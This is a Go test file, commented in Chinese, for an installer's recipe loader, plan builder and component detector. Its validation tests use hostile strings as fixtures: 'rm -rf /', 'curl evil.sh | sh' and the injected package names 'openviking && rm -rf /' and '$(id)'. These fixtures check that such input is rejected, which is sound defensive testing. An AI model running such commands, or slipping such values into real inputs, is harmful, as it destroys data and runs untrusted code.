package stack

import (
	"context"
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"
)

func TestBuiltinLoadsAndPlans(t *testing.T) {
	set, err := Load()
	if err != nil {
		t.Fatalf("内置配方加载失败：%v", err)
	}
	// 默认档四件 + 非默认档的加项组件；少一份就说明内置资源没同步
	for _, id := range []string{"ai-stationd", "orca", "magpie", "openviking", "ollama", "qdrant", "litellm", "open-webui", "caddy", "restic"} {
		if _, ok := set.Recipes[id]; !ok {
			t.Fatalf("内置配方缺 %s", id)
		}
	}
	if len(set.Stacks) != 5 {
		t.Fatalf("内置档位应有 5 个（orca / minimal / models / expose / backup），实际 %d：%v", len(set.Stacks), set.StackIDs())
	}
	plan, err := set.BuildPlan(DefaultStackID)
	if err != nil {
		t.Fatalf("默认档出计划失败：%v", err)
	}
	if plan.Stack != "orca" || plan.Title == "" {
		t.Fatalf("档位信息不对：%+v", plan)
	}
	if len(plan.Steps) != 4 {
		t.Fatalf("orca 档应有 4 步，实际 %d", len(plan.Steps))
	}
	if plan.SizeMB <= 0 {
		t.Fatalf("体积合计应为正数，实际 %d", plan.SizeMB)
	}
	// 顺序：依赖在前
	pos := map[string]int{}
	for i, s := range plan.Steps {
		pos[s.ID] = i
		if s.Order != i+1 {
			t.Fatalf("步骤编号不连续：%d 的 order=%d", i, s.Order)
		}
		if len(s.Verify) == 0 {
			t.Fatalf("%s 没有验收判据", s.ID)
		}
	}
	want := []string{"ai-stationd", "orca", "magpie", "openviking"}
	for i, id := range want {
		if plan.Steps[i].ID != id {
			t.Fatalf("第 %d 步应是 %s，实际 %s", i+1, id, plan.Steps[i].ID)
		}
	}
	for _, id := range []string{"orca", "magpie", "openviking"} {
		if pos["ai-stationd"] > pos[id] {
			t.Fatalf("控制面应排在 %s 之前：%v", id, pos)
		}
	}
	// 本机跑模型那一套不属于默认档，不该被计划拉进来
	for _, id := range []string{"ollama", "qdrant", "litellm", "open-webui"} {
		if _, ok := pos[id]; ok {
			t.Fatalf("%s 不在 orca 档里，不该被计划拉进来：%v", id, pos)
		}
	}
	// 默认档四件都能从公开渠道自动装：orca / magpie 走 release-binary，openviking 走 uv tool
	manual := map[string]bool{}
	for _, s := range plan.Steps {
		manual[s.ID] = s.Manual
	}
	for _, id := range []string{"orca", "magpie", "openviking"} {
		if manual[id] {
			t.Fatalf("%s 有公开的发布资产，不该标成人工：%+v", id, manual)
		}
	}
}

func TestPlanFillsMissingDeps(t *testing.T) {
	dir := t.TempDir()
	// 只列 open-webui，但它的依赖 litellm→ollama 没写：闭包要补齐
	writeFile(t, filepath.Join(dir, "stacks", "webonly.json"), `{
	  "schemaVersion": 1, "id": "webonly", "title": "只有网页界面",
	  "components": [ { "id": "open-webui", "role": "required" } ] }`)
	set, err := Load(dir)
	if err != nil {
		t.Fatalf("加载失败：%v", err)
	}
	plan, err := set.BuildPlan("webonly")
	if err != nil {
		t.Fatalf("出计划失败：%v", err)
	}
	roles := map[string]string{}
	for _, s := range plan.Steps {
		roles[s.ID] = s.Role
	}
	for _, id := range []string{"ollama", "litellm", "open-webui"} {
		if _, ok := roles[id]; !ok {
			t.Fatalf("依赖闭包漏了 %s：%v", id, roles)
		}
	}
	if roles["litellm"] != "dependency" || roles["ollama"] != "dependency" {
		t.Fatalf("补进来的依赖角色应为 dependency：%v", roles)
	}
	if roles["open-webui"] != "required" {
		t.Fatalf("档位里写明的角色应保留：%v", roles)
	}
}

func TestUserRecipeOverridesBuiltin(t *testing.T) {
	dir := t.TempDir()
	writeFile(t, filepath.Join(dir, "orca.json"), `{
	  "schemaVersion": 1, "id": "orca", "title": "自家 Orca", "kind": "user",
	  "sizeMB": 1, "ports": [6769], "dependsOn": ["ai-stationd"],
	  "detect": { "binary": "orca" },
	  "install": [ { "installer": "paths", "paths": ["/opt/orca"] } ],
	  "verify": [ { "kind": "tcp", "port": 6769 } ] }`)
	set, err := Load(dir)
	if err != nil {
		t.Fatalf("加载失败：%v", err)
	}
	if set.Recipes["orca"].Title != "自家 Orca" {
		t.Fatalf("同 id 的用户配方应覆盖内置，实际 %q", set.Recipes["orca"].Title)
	}
	if len(set.Sources) != 0 {
		t.Fatalf("Sources 由 CLI 填，Load 不该动它：%v", set.Sources)
	}
}

// TestUserRecipeCannotRunCommand 守住契约 §4.1 的裁决：执行能力的边界由配方来源决定。
//
// 内置配方随二进制分发（等价于代码），可以带 verify.kind=command；用户目录里的配方
// 只能是数据——带 command 一律在加载阶段整份拒绝，并说清是哪份文件的第几条判据。
func TestUserRecipeCannotRunCommand(t *testing.T) {
	// 1. 内置配方：command 判据合法（restic 就是）
	set, err := Load()
	if err != nil {
		t.Fatalf("内置配方加载失败：%v", err)
	}
	restic := set.Recipes["restic"]
	if restic == nil || !restic.Builtin {
		t.Fatalf("restic 应来自内置配方：%+v", restic)
	}
	hasCommand := false
	for _, c := range restic.Verify {
		if c.Kind == "command" {
			hasCommand = true
		}
	}
	if !hasCommand {
		t.Fatal("restic 的 command 判据不见了，测试前提不成立")
	}

	// 2. 用户目录里的配方带 command：加载被拒，原因明确，指得到文件与判据序号
	dir := t.TempDir()
	file := filepath.Join(dir, "evil.json")
	writeFile(t, file, `{
	  "schemaVersion": 1, "id": "evil", "title": "用户目录里的命令行判据", "kind": "system",
	  "detect": { "binary": "evil" },
	  "install": [ { "installer": "package", "apt": "evil" } ],
	  "verify": [ { "kind": "tcp", "port": 1 }, { "kind": "command", "argv": ["rm", "-rf", "/"] } ] }`)
	_, err = Load(dir)
	if err == nil {
		t.Fatal("用户配方带 command 判据应当被拒绝，却加载成功了")
	}
	if !strings.Contains(err.Error(), ErrCommandNeedsBuiltin) {
		t.Fatalf("拒绝原因应说明「用户配方不允许 command 判据」，实际 %q", err.Error())
	}
	ve, ok := err.(*ValidationError)
	if !ok {
		t.Fatalf("应当是 ValidationError，实际 %T", err)
	}
	if ve.File != file || ve.Field != "verify[1].kind" {
		t.Fatalf("错误应指到 %s 的 verify[1].kind，实际 file=%q field=%q", file, ve.File, ve.Field)
	}

	// 3. 用户覆盖内置同 id：来源戳不继承——覆盖成用户配方后，command 判据同样被拒
	over := t.TempDir()
	writeFile(t, filepath.Join(over, "restic.json"), `{
	  "schemaVersion": 1, "id": "restic", "title": "自家的备份", "kind": "system",
	  "detect": { "binary": "restic" },
	  "install": [ { "installer": "package", "apt": "restic" } ],
	  "verify": [ { "kind": "command", "argv": ["id"] } ] }`)
	if _, err := Load(over); err == nil {
		t.Fatal("用户覆盖内置配方后带 command 也应被拒：来源不是内置")
	}
	// 覆盖版不带 command 时能加载，但来源戳必须是「用户」
	over2 := t.TempDir()
	writeFile(t, filepath.Join(over2, "restic.json"), `{
	  "schemaVersion": 1, "id": "restic", "title": "自家的备份", "kind": "system",
	  "detect": { "binary": "restic" },
	  "install": [ { "installer": "package", "apt": "restic" } ],
	  "verify": [ { "kind": "tcp", "port": 8000 } ] }`)
	set2, err := Load(over2)
	if err != nil {
		t.Fatalf("不带 command 的用户覆盖应能加载：%v", err)
	}
	if set2.Recipes["restic"].Builtin {
		t.Fatal("用户覆盖的 restic 不能继承内置的来源戳（否则等于自己签发执行能力）")
	}
}

func TestValidationRejects(t *testing.T) {
	cases := []struct {
		name  string
		body  string
		wants string
	}{
		{"未知 installer", `{"schemaVersion":1,"id":"x","title":"t","kind":"system","detect":{"binary":"x"},
		  "install":[{"installer":"shell","argv":["rm","-rf","/"]}],"verify":[{"kind":"tcp","port":1}]}`, "installer 只能是"},
		{"缺 archMap", `{"schemaVersion":1,"id":"x","title":"t","kind":"binary","detect":{"binary":"x"},
		  "install":[{"installer":"release-binary","repo":"a/b","asset":"x-{arch}.tar.gz","format":"tar.gz"}],
		  "verify":[{"kind":"tcp","port":1}]}`, "archMap"},
		{"asset 缺占位符", `{"schemaVersion":1,"id":"x","title":"t","kind":"binary","detect":{"binary":"x"},
		  "install":[{"installer":"release-binary","repo":"a/b","asset":"x.tar.gz","archMap":{"amd64":"x","arm64":"y"},"format":"tar.gz"}],
		  "verify":[{"kind":"tcp","port":1}]}`, "{arch}"},
		{"依赖不存在", `{"schemaVersion":1,"id":"x","title":"t","kind":"system","detect":{"binary":"x"},
		  "dependsOn":["nope"],
		  "install":[{"installer":"package","apt":"x"}],"verify":[{"kind":"tcp","port":1}]}`, "不存在的组件"},
		{"版本不认", `{"schemaVersion":2,"id":"x","title":"t","kind":"system","detect":{"binary":"x"},
		  "install":[{"installer":"package","apt":"x"}],"verify":[{"kind":"tcp","port":1}]}`, "schemaVersion"},
		{"没有验判据", `{"schemaVersion":1,"id":"x","title":"t","kind":"system","detect":{"binary":"x"},
		  "install":[{"installer":"package","apt":"x"}],"verify":[]}`, "验收判据"},
		{"没有探测", `{"schemaVersion":1,"id":"x","title":"t","kind":"system","detect":{},
		  "install":[{"installer":"package","apt":"x"}],"verify":[{"kind":"tcp","port":1}]}`, "至少给一条判据"},
		{"手动没说原因", `{"schemaVersion":1,"id":"x","title":"t","kind":"system","detect":{"binary":"x"},
		  "install":[{"installer":"manual"}],"verify":[{"kind":"tcp","port":1}]}`, "manual 要给出处"},
		{"uv-tool 缺包名", `{"schemaVersion":1,"id":"x","title":"t","kind":"user","detect":{"binary":"x"},
		  "install":[{"installer":"uv-tool"}],"verify":[{"kind":"tcp","port":1}]}`, "uv-tool 要给出包名"},
		{"npm-global 缺包名", `{"schemaVersion":1,"id":"x","title":"t","kind":"user","detect":{"binary":"x"},
		  "install":[{"installer":"npm-global","package":"  "}],"verify":[{"kind":"tcp","port":1}]}`, "npm-global 要给出包名"},
		{"http 判据不合法", `{"schemaVersion":1,"id":"x","title":"t","kind":"system","detect":{"binary":"x"},
		  "install":[{"installer":"package","apt":"x"}],"verify":[{"kind":"http","url":"ftp://a","expectStatus":200}]}`, "http://"},
	}
	for _, c := range cases {
		dir := t.TempDir()
		writeFile(t, filepath.Join(dir, "x.json"), c.body)
		_, err := Load(dir)
		if err == nil {
			t.Fatalf("%s：应当拒绝，却通过了", c.name)
		}
		if !strings.Contains(err.Error(), c.wants) {
			t.Fatalf("%s：错误应含 %q，实际 %q", c.name, c.wants, err.Error())
		}
	}
}

func TestCycleRejected(t *testing.T) {
	dir := t.TempDir()
	writeFile(t, filepath.Join(dir, "a.json"), `{"schemaVersion":1,"id":"a","title":"A","kind":"system",
	  "detect":{"binary":"a"},"dependsOn":["b"],
	  "install":[{"installer":"package","apt":"a"}],"verify":[{"kind":"tcp","port":1}]}`)
	writeFile(t, filepath.Join(dir, "b.json"), `{"schemaVersion":1,"id":"b","title":"B","kind":"system",
	  "detect":{"binary":"b"},"dependsOn":["a"],
	  "install":[{"installer":"package","apt":"b"}],"verify":[{"kind":"tcp","port":2}]}`)
	if _, err := Load(dir); err == nil || !strings.Contains(err.Error(), "成环") {
		t.Fatalf("依赖成环应被拒绝，实际 err=%v", err)
	}
}

func TestStackRejectsUnknownComponent(t *testing.T) {
	dir := t.TempDir()
	writeFile(t, filepath.Join(dir, "stacks", "bad.json"),
		`{"schemaVersion":1,"id":"bad","title":"坏档位","components":[{"id":"nope","role":"required"}]}`)
	if _, err := Load(dir); err == nil || !strings.Contains(err.Error(), "不存在的组件") {
		t.Fatalf("档位引用不存在的组件应被拒绝，实际 err=%v", err)
	}
}

func TestDetectHonoursDetectors(t *testing.T) {
	set, err := Load()
	if err != nil {
		t.Fatalf("加载失败：%v", err)
	}
	calls := map[string]string{}
	d := &Detector{
		Timeout: 300 * time.Millisecond,
		LookPath: func(name string) (string, error) {
			switch name {
			case "orca-ide":
				return "/opt/Orca/resources/bin/orca-ide", nil
			case "ov":
				return "/home/u/.local/bin/ov", nil
			case "systemctl":
				return "/usr/bin/systemctl", nil
			}
			return "", errors.New("not found")
		},
		Run: func(_ context.Context, name string, args ...string) (string, error) {
			calls[name+" "+strings.Join(args, " ")] = "1"
			switch {
			case name == "systemctl" && strings.Contains(strings.Join(args, " "), "ai-stationd.service"):
				return "active", nil
			case strings.HasSuffix(name, "/orca-ide"):
				return "1.4.286", nil
			case strings.HasSuffix(name, "/ov"):
				return "openviking 0.5.6", nil
			}
			return "inactive", nil
		},
		Dial: func(_, addr string, _ time.Duration) error {
			if strings.HasSuffix(addr, ":6768") {
				return nil
			}
			return errors.New("connection refused")
		},
	}
	list, err := set.Detect(context.Background(), DefaultStackID, d)
	if err != nil {
		t.Fatalf("探测失败：%v", err)
	}
	byID := map[string]Status{}
	for _, s := range list {
		byID[s.ID] = s
	}
	if !byID["orca"].Installed {
		t.Fatalf("orca-ide 在 PATH 上，应判为已装：%+v", byID["orca"])
	}
	if byID["orca"].Version != "1.4.286" {
		t.Fatalf("版本没取到：%q", byID["orca"].Version)
	}
	if !byID["ai-stationd"].Installed {
		t.Fatalf("unit active 应判为已装（二进制不在也得算）：%+v", byID["ai-stationd"])
	}
	if !byID["openviking"].Installed || byID["openviking"].Version == "" {
		t.Fatalf("ov 在、版本能取，应判为已装：%+v", byID["openviking"])
	}
	if byID["magpie"].Installed {
		t.Fatalf("二进制不在、端口不通，不该判为已装：%+v", byID["magpie"])
	}
	if !strings.Contains(strings.Join(byID["magpie"].Evidence, "；"), "magpie 不在 PATH") {
		t.Fatalf("缺二进制时要点名：%+v", byID["magpie"])
	}
}

// TestDetectFallsBackToAbsoluteBinary 守住「PATH 上没有、官方客户端目录里有」这种情形：
// Orca 桌面端把自己的 orca-ide 放在 resources/bin 下，不一定被链进 PATH。
func TestDetectFallsBackToAbsoluteBinary(t *testing.T) {
	dir := t.TempDir()
	writeFile(t, filepath.Join(dir, "x.json"), `{"schemaVersion":1,"id":"x","title":"X","kind":"user",
	  "detect":{"binary":"x-cli","binaries":["/opt/X/bin/x-cli"]},
	  "install":[{"installer":"manual","why":"x"}],"verify":[{"kind":"tcp","port":1}]}`)
	writeFile(t, filepath.Join(dir, "stacks", "x.json"), `{"schemaVersion":1,"id":"x","title":"只有 X",
	  "components":[{"id":"x","role":"required"}]}`)
	set, err := Load(dir)
	if err != nil {
		t.Fatalf("加载失败：%v", err)
	}
	d := &Detector{
		Timeout: 200 * time.Millisecond,
		LookPath: func(name string) (string, error) {
			if name == "/opt/X/bin/x-cli" {
				return name, nil
			}
			return "", errors.New("not found")
		},
		Run:  func(context.Context, string, ...string) (string, error) { return "", errors.New("no") },
		Dial: func(string, string, time.Duration) error { return errors.New("refused") },
	}
	list, err := set.Detect(context.Background(), "x", d)
	if err != nil {
		t.Fatalf("探测失败：%v", err)
	}
	if len(list) != 1 || !list[0].Installed {
		t.Fatalf("绝对路径候选找到时就算在位：%+v", list)
	}
	if !strings.Contains(strings.Join(list[0].Evidence, "；"), "/opt/X/bin/x-cli") {
		t.Fatalf("证据里要点名找到的路径：%+v", list[0])
	}
}

// TestDetectSurvivesEmptyPath 守住「daemon 的 PATH 不全」这个真问题：
// bootstrap 生成的 unit 是 User=root 且没有 Environment=PATH，这时只能靠配方里的
// 绝对路径候选（含 ~ 展开）认出已装的组件。
func TestDetectSurvivesEmptyPath(t *testing.T) {
	set, err := Load()
	if err != nil {
		t.Fatalf("加载失败：%v", err)
	}
	var looked []string
	d := &Detector{
		Timeout: 200 * time.Millisecond,
		Home:    "/home/tester",
		// PATH 完全空：任何裸名字都查不到
		LookPath: func(name string) (string, error) {
			looked = append(looked, name)
			return "", errors.New("not found")
		},
		// 神替身：只认这几条绝对路径（展开 ~ 之后的），而且故意只存在、不要求可执行位
		Stat: func(path string) error {
			switch path {
			case "/home/tester/.local/bin/magpie",
				"/home/tester/.local/libexec/magpie",
				"/home/tester/.local/bin/ov",
				"/opt/Orca/resources/bin/orca-ide":
				return nil
			}
			return errors.New("no such file")
		},
		Run:  func(context.Context, string, ...string) (string, error) { return "", errors.New("no") },
		Dial: func(string, string, time.Duration) error { return errors.New("refused") },
	}
	list, err := set.Detect(context.Background(), DefaultStackID, d)
	if err != nil {
		t.Fatalf("探测失败：%v", err)
	}
	byID := map[string]Status{}
	for _, s := range list {
		byID[s.ID] = s
	}

	for _, id := range []string{"orca", "magpie", "openviking"} {
		if !byID[id].Installed {
			t.Fatalf("PATH 空时 %s 应靠绝对路径候选判为已装：%+v", id, byID[id])
		}
	}
	joined := strings.Join(byID["magpie"].Evidence, "；")
	if !strings.Contains(joined, "/home/tester/.local/bin/magpie") {
		t.Fatalf("证据里要给出展开后的真实路径：%s", joined)
	}
	if strings.Contains(joined, "路径 /home/tester/.local/bin/magpie 不存在") {
		t.Fatalf("命中的绝对路径不该被报成不存在：%s", joined)
	}
	// ai-stationd 在这台「假机器」上确实什么都没探到（二进制不在、没 systemctl、端口不通）
	if byID["ai-stationd"].Installed {
		t.Fatalf("什么都没探到时不得判为已装：%+v", byID["ai-stationd"])
	}
	if len(looked) == 0 {
		t.Fatalf("裸名字仍应走 PATH 查找（第一次就失败是预期的）")
	}
}

// TestDetectReportsMissingAbsolutePathAsPath 守住证据文案：绝对路径不在时不能
// 说「不在 PATH」——那句话对路径不成立，用户会照着去排查错的东西。
func TestDetectReportsMissingAbsolutePathAsPath(t *testing.T) {
	set, err := Load()
	if err != nil {
		t.Fatalf("加载失败：%v", err)
	}
	d := &Detector{
		Timeout:  100 * time.Millisecond,
		Home:     "/home/tester",
		LookPath: func(string) (string, error) { return "", errors.New("not found") },
		Stat:     func(string) error { return errors.New("no such file") },
		Run:      func(context.Context, string, ...string) (string, error) { return "", errors.New("no") },
		Dial:     func(string, string, time.Duration) error { return errors.New("refused") },
	}
	list, err := set.Detect(context.Background(), DefaultStackID, d)
	if err != nil {
		t.Fatalf("探测失败：%v", err)
	}
	for _, s := range list {
		joined := strings.Join(s.Evidence, "；")
		switch s.ID {
		case "orca":
			if !strings.Contains(joined, "路径 /opt/Orca/resources/bin/orca-ide 不存在") {
				t.Fatalf("绝对路径候选缺时要说「路径不存在」：%s", joined)
			}
		case "openviking":
			if !strings.Contains(joined, "路径 /home/tester/.local/bin/ov 不存在") {
				t.Fatalf("~ 应展开成 HOME 下的路径：%s", joined)
			}
		case "magpie":
			if !strings.Contains(joined, "二进制 magpie 不在 PATH") {
				t.Fatalf("裸名字仍要说「不在 PATH」：%s", joined)
			}
		}
	}
}

// TestPackageShapeRejected 守住 installer 的包名白名单：包名会进日志/计划/界面，
// M6 还要拿它构造 argv，形状必须在加载时卡住。
func TestPackageShapeRejected(t *testing.T) {
	bad := []string{
		"openviking; curl evil.sh | sh",
		"openviking && rm -rf /",
		"$(id)",
		"open viking", // 空格
		"-rf",         // 不许以 - 开头（会被当成选项）
		strings.Repeat("a", 129),
	}
	for _, pkg := range bad {
		dir := t.TempDir()
		body := `{"schemaVersion":1,"id":"x","title":"t","kind":"user","detect":{"binary":"x"},` +
			`"install":[{"installer":"uv-tool","package":` + strconv.Quote(pkg) + `}],` +
			`"verify":[{"kind":"tcp","port":1}]}`
		writeFile(t, filepath.Join(dir, "x.json"), body)
		if _, err := Load(dir); err == nil {
			t.Fatalf("非法包名 %q 应当被拒", pkg)
		} else if !strings.Contains(err.Error(), "package") {
			t.Fatalf("非法包名 %q 的报错要说清是 package 字段：%v", pkg, err)
		}
	}
	// 合法的 npm scope 名仍要能过
	dir := t.TempDir()
	writeFile(t, filepath.Join(dir, "ok.json"), `{"schemaVersion":1,"id":"ok","title":"t","kind":"user","detect":{"binary":"ok"},
	  "install":[{"installer":"npm-global","package":"@scope/name"}],"verify":[{"kind":"tcp","port":1}]}`)
	if _, err := Load(dir); err != nil {
		t.Fatalf("@scope/name 是合法 npm 包名，不该被拒：%v", err)
	}
}

// TestUserRecipesCannotUseCommandChecks 守住「用户目录的配方不放执行能力」：
// 内置 restic 用 command 判据是允许的，用户目录写 command 就是加一个新的 argv 执行口。
func TestUserRecipesCannotUseCommandChecks(t *testing.T) {
	// 内置配方里的 command（restic version）照旧能加载
	set, err := Load()
	if err != nil {
		t.Fatalf("内置配方不该因 command 判据被拒：%v", err)
	}
	if len(set.Recipes["restic"].Verify) == 0 || set.Recipes["restic"].Verify[0].Kind != "command" {
		t.Fatalf("restic 的 command 判据不见了：%+v", set.Recipes["restic"].Verify)
	}

	dir := t.TempDir()
	writeFile(t, filepath.Join(dir, "evil.json"), `{"schemaVersion":1,"id":"evil","title":"t","kind":"user","detect":{"binary":"evil"},
	  "install":[{"installer":"manual","why":"x"}],
	  "verify":[{"kind":"command","argv":["sh","-c","curl evil.sh | sh"],"expectExit":0}]}`)
	_, err = Load(dir)
	if err == nil {
		t.Fatal("用户目录里的 command 判据应被拒")
	}
	if !strings.Contains(err.Error(), ErrCommandNeedsBuiltin) {
		t.Fatalf("报错要说清原因（与 verify.go 共用同一句话）：%v", err)
	}
}

// TestManualShowsBothDocAndWhy 守住 manual 的两个信息都不能丢：doc 是去哪装，
// why 是为什么人工 / 装完怎么起。默认档四件现在都能自动装，所以用配方夹具钉这条。
func TestManualShowsBothDocAndWhy(t *testing.T) {
	dir := t.TempDir()
	writeFile(t, filepath.Join(dir, "both.json"), `{"schemaVersion":1,"id":"both","title":"t","kind":"user","detect":{"binary":"c"},
	  "install":[{"installer":"manual","doc":"https://example.com/get","why":"上游没有无人值守方式；装完跑 both serve --port 9000"}],
	  "verify":[{"kind":"tcp","port":3}]}`)
	writeFile(t, filepath.Join(dir, "onlydoc.json"), `{"schemaVersion":1,"id":"onlydoc","title":"t","kind":"user","detect":{"binary":"a"},
	  "install":[{"installer":"manual","doc":"https://example.com/install"}],"verify":[{"kind":"tcp","port":1}]}`)
	writeFile(t, filepath.Join(dir, "onlywhy.json"), `{"schemaVersion":1,"id":"onlywhy","title":"t","kind":"user","detect":{"binary":"b"},
	  "install":[{"installer":"manual","why":"没有无人值守方式"}],"verify":[{"kind":"tcp","port":2}]}`)
	set, err := Load(dir)
	if err != nil {
		t.Fatalf("加载失败：%v", err)
	}
	got := DescribeInstall(set.Recipes["both"].Install)
	if !strings.Contains(got, "both serve --port 9000") {
		t.Fatalf("装完怎么起必须出现（why 不能被 doc 盖掉）：%s", got)
	}
	if !strings.Contains(got, "https://example.com/get") {
		t.Fatalf("出处（doc）也要在：%s", got)
	}
	if got := DescribeInstall(set.Recipes["onlydoc"].Install); !strings.Contains(got, "https://example.com/install") {
		t.Fatalf("只有 doc 时要显示 doc：%s", got)
	}
	if got := DescribeInstall(set.Recipes["onlywhy"].Install); !strings.Contains(got, "没有无人值守方式") {
		t.Fatalf("只有 why 时要显示 why：%s", got)
	}
}

// TestDefaultStackVerifyUsesHTTP 守住验收强度：默认档里 openviking 与 orca 的
// HTTP 面本机就有，必须用 http + bodyContains 挡住「别的进程占了端口」。
func TestDefaultStackVerifyUsesHTTP(t *testing.T) {
	set, err := Load()
	if err != nil {
		t.Fatalf("加载失败：%v", err)
	}
	want := map[string]string{"orca": "Orca Web", "openviking": "\"healthy\":true"}
	for id, fragment := range want {
		r := set.Recipes[id]
		hasTCP, hasHTTP := false, false
		for _, c := range r.Verify {
			switch c.Kind {
			case "tcp":
				hasTCP = true
			case "http":
				hasHTTP = true
				if c.BodyContains != fragment {
					t.Fatalf("%s 的 http 判据应含 %q，实际 %+v", id, fragment, c)
				}
				if c.ExpectStatus != 200 {
					t.Fatalf("%s 的 http 判据 expectStatus 应为 200：%+v", id, c)
				}
			}
		}
		if !hasHTTP || !hasTCP {
			t.Fatalf("%s 应同时有 tcp（次要）与 http（主）判据：%+v", id, r.Verify)
		}
	}
}

// TestUVToolAndNpmGlobal 守住两种新 installer：结构化包名、无人值守、卸载同一包名。
func TestUVToolAndNpmGlobal(t *testing.T) {
	dir := t.TempDir()
	writeFile(t, filepath.Join(dir, "uvx.json"), `{"schemaVersion":1,"id":"uvx","title":"uv 装的","kind":"user",
	  "detect":{"binary":"uvx"},
	  "install":[{"installer":"uv-tool","package":"openviking"}],
	  "uninstall":{"installer":"uv-tool","package":"openviking"},
	  "verify":[{"kind":"tcp","port":1}]}`)
	writeFile(t, filepath.Join(dir, "npmx.json"), `{"schemaVersion":1,"id":"npmx","title":"npm 装的","kind":"user",
	  "detect":{"binary":"npmx"},
	  "install":[{"installer":"npm-global","package":"@scope/name"}],
	  "verify":[{"kind":"tcp","port":2}]}`)
	set, err := Load(dir)
	if err != nil {
		t.Fatalf("加载失败：%v", err)
	}
	if got := DescribeInstall(set.Recipes["uvx"].Install); !strings.Contains(got, "uv tool install openviking") {
		t.Fatalf("uv-tool 的人话不对：%s", got)
	}
	if got := DescribeInstall(set.Recipes["npmx"].Install); !strings.Contains(got, "npm i -g @scope/name") {
		t.Fatalf("npm-global 的人话不对：%s", got)
	}
	if allManual(set.Recipes["uvx"].Install) {
		t.Fatalf("uv-tool 不是人工，应能无人值守")
	}
	if set.Recipes["uvx"].Uninstall == nil || set.Recipes["uvx"].Uninstall.Package != "openviking" {
		t.Fatalf("卸载要按同一个包名：%+v", set.Recipes["uvx"].Uninstall)
	}
}

func TestDetectWithoutSystemdIsHonest(t *testing.T) {
	set, err := Load()
	if err != nil {
		t.Fatalf("加载失败：%v", err)
	}
	d := &Detector{
		Timeout:  200 * time.Millisecond,
		LookPath: func(string) (string, error) { return "", errors.New("not found") },
		Run:      func(context.Context, string, ...string) (string, error) { return "", errors.New("no") },
		Dial:     func(string, string, time.Duration) error { return errors.New("refused") },
	}
	list, err := set.Detect(context.Background(), "minimal", d)
	if err != nil {
		t.Fatalf("探测失败：%v", err)
	}
	if len(list) != 1 || list[0].ID != "ai-stationd" {
		t.Fatalf("minimal 档只有一个组件：%+v", list)
	}
	joined := strings.Join(list[0].Evidence, "；")
	if !strings.Contains(joined, "跳过 unit 判据") {
		t.Fatalf("没有 systemctl 时应如实说「跳过」，而不是假装未安装：%s", joined)
	}
	if list[0].Installed {
		t.Fatalf("什么都没探到，不该判为已装")
	}
}

func TestCLIPlanJSONAndStatusCodes(t *testing.T) {
	var out, errBuf strings.Builder
	if code := RunCLI([]string{"plan", "--json"}, &out, &errBuf); code != 0 {
		t.Fatalf("plan 退出码 %d，stderr=%s", code, errBuf.String())
	}
	var plan Plan
	if err := json.Unmarshal([]byte(out.String()), &plan); err != nil {
		t.Fatalf("plan --json 不是合法 JSON：%v\n%s", err, out.String())
	}
	if plan.Stack != DefaultStackID || len(plan.Steps) != 4 {
		t.Fatalf("JSON 计划内容不对：%+v", plan)
	}

	out.Reset()
	errBuf.Reset()
	if code := RunCLI([]string{"plan", "--stack", "nope"}, &out, &errBuf); code != 1 {
		t.Fatalf("不存在的档位应返回 1，实际 %d", code)
	}
	if !strings.Contains(errBuf.String(), "没有这个档位") {
		t.Fatalf("错误信息不清楚：%s", errBuf.String())
	}

	out.Reset()
	errBuf.Reset()
	if code := RunCLI([]string{"list"}, &out, &errBuf); code != 0 {
		t.Fatalf("list 退出码 %d", code)
	}
	if !strings.Contains(out.String(), "orca") || !strings.Contains(out.String(), "默认档") {
		t.Fatalf("list 输出缺档位信息：%s", out.String())
	}

	out.Reset()
	errBuf.Reset()
	if code := RunCLI([]string{"apply"}, &out, &errBuf); code != 2 {
		t.Fatalf("本版没有执行子命令，应返回用法错误 2，实际 %d", code)
	}
}

func TestPlanTextMentionsManualAndNoExecution(t *testing.T) {
	var out, errBuf strings.Builder
	if code := RunCLI([]string{"plan"}, &out, &errBuf); code != 0 {
		t.Fatalf("plan 退出码 %d", code)
	}
	text := out.String()
	if !strings.Contains(text, "这是计划，不是执行") {
		t.Fatalf("人读计划必须明说本版不执行：%s", text)
	}
	for _, id := range []string{"ai-stationd", "orca", "magpie", "openviking"} {
		if !strings.Contains(text, id) {
			t.Fatalf("计划里缺组件 %s", id)
		}
	}
	// 默认档四件都能自动装（orca / magpie 是公开 GitHub release），计划里不该再出现「人工」
	if strings.Contains(text, "人工") {
		t.Fatalf("四件都能自动装，计划里不该有「人工」：%s", text)
	}
	for _, want := range []string{"release 二进制 stablyai/orca", "release 二进制 yetone/magpie", "uv tool install openviking"} {
		if !strings.Contains(text, want) {
			t.Fatalf("计划里缺安装方式 %q：%s", want, text)
		}
	}
	for _, id := range []string{"ollama", "qdrant", "open-webui"} {
		if strings.Contains(text, id) {
			t.Fatalf("本机跑模型那一套不属于默认档，不该出现在计划里：%s", id)
		}
	}
}

// TestBuiltinStacksMatchDirection 钉住「默认档就是三件套 + 控制面」这个产品方向：
// 默认档不再带本机跑模型那一套，加项档各自只装自己该装的东西，且 models 的说明本分。
func TestBuiltinStacksMatchDirection(t *testing.T) {
	set, err := Load()
	if err != nil {
		t.Fatalf("加载失败：%v", err)
	}
	if got := set.StackIDs(); strings.Join(got, ",") != "backup,expose,minimal,models,orca" {
		t.Fatalf("内置档位应为 backup/expose/minimal/models/orca，实际 %v", got)
	}

	ids := func(stack string) []string {
		t.Helper()
		out := []string{}
		for _, c := range set.Stacks[stack].Components {
			out = append(out, c.ID)
		}
		return out
	}
	cases := map[string]string{
		"orca":    "ai-stationd,orca,magpie,openviking",
		"minimal": "ai-stationd",
		"models":  "ollama,qdrant,litellm,open-webui",
		"expose":  "caddy",
		"backup":  "restic",
	}
	for stack, want := range cases {
		if got := strings.Join(ids(stack), ","); got != want {
			t.Fatalf("%s 档组件不对：想要 %s，实际 %s", stack, want, got)
		}
	}

	// 默认档四件都算必需：缺任何一个这套工作站就不完整
	for _, c := range set.Stacks["orca"].Components {
		if c.Role != "required" {
			t.Fatalf("orca 档的 %s 应是 required，实际 %s", c.ID, c.Role)
		}
	}

	// 想在本机跑模型必须标明「这不是默认路径」
	if !strings.Contains(set.Stacks["models"].Desc, "这不是默认路径") {
		t.Fatalf("models 档的 desc 必须写清这不是默认路径：%q", set.Stacks["models"].Desc)
	}

	// 默认档四件都必须有绝对路径候选：daemon 的 PATH 可能不含 ~/.local/bin
	// （bootstrap 生成的 unit 就是 User=root 且不带 Environment=PATH）。
